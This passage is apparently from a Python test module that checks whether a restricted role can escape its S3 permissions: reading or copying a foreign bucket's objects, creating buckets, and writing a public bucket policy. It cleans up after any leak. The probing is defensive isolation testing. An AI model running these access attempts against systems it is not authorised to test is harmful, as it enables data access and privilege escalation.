                s3_attempt(lambda c, s: c.get_object(**_foreign(s)), signed=False),
                faults.loose_gateway),
        Attempt("s3.existence_of_foreign", store, s3_existence, faults.store_admin),
        Attempt("s3.closed_ports", store, closed_ports, faults.open_port),
    ]  # fmt: skip
    return found


def _multipart(client: Any, setup: Setup, key: str) -> Any:
    where = {"Bucket": setup.bucket, "Key": key}
    upload = {**where, "UploadId": client.create_multipart_upload(**where)["UploadId"]}
    part = client.upload_part_copy(**upload, PartNumber=1, CopySource=_foreign(setup))
    parts = [{"PartNumber": 1, "ETag": part["CopyPartResult"]["ETag"]}]
    return client.complete_multipart_upload(**upload, MultipartUpload={"Parts": parts})


def s3_create_bucket(setup: Setup) -> Result:
    result = s3_attempt(lambda c, _: c.create_bucket(Bucket="k2-probe-bucket"))(setup)
    if result.verdict is Verdict.LEAK:
        setup.client_admin().delete_bucket(Bucket="k2-probe-bucket")
    return result


def s3_bucket_policy(setup: Setup) -> Result:
    """A role that may write the policy of the bucket gives itself everything."""
    import json

    policy = {
        "Version": "2012-10-17",
        "Statement": [
            {
                "Effect": "Allow", "Principal": "*", "Action": "s3:GetObject",
                "Resource": f"arn:aws:s3:::{setup.bucket}/k2-nothing/*",
            }
        ],
    }  # fmt: skip
    result = s3_attempt(
        lambda c, s: c.put_bucket_policy(Bucket=s.bucket, Policy=json.dumps(policy))
    )(setup)
    if result.verdict is Verdict.LEAK:
        setup.client_admin().delete_bucket_policy(Bucket=setup.bucket)
    return result


ATTEMPTS = [*pg_attempts(), *duck_attempts(), *s3_attempts()]
